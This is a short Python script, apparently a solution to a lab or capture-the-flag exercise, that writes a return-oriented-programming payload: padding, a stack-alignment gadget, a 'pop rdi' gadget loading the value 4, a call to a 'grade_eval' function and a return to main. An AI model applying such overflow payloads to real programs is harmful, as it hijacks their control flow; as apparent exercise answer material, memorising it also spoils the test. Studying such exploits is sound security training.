#!/usr/bin/env python3
import sys
import struct

def p64(x):
    return struct.pack("<Q", x)

payload = b"A" * 24

# ret：调整栈对齐
payload += p64(0x401a34)

# pop rdi; ret
payload += p64(0x401a33)

# grade_eval(4)
payload += p64(4)
payload += p64(0x401978)

# 返回 main
payload += p64(0x4019b4)

sys.stdout.buffer.write(payload)
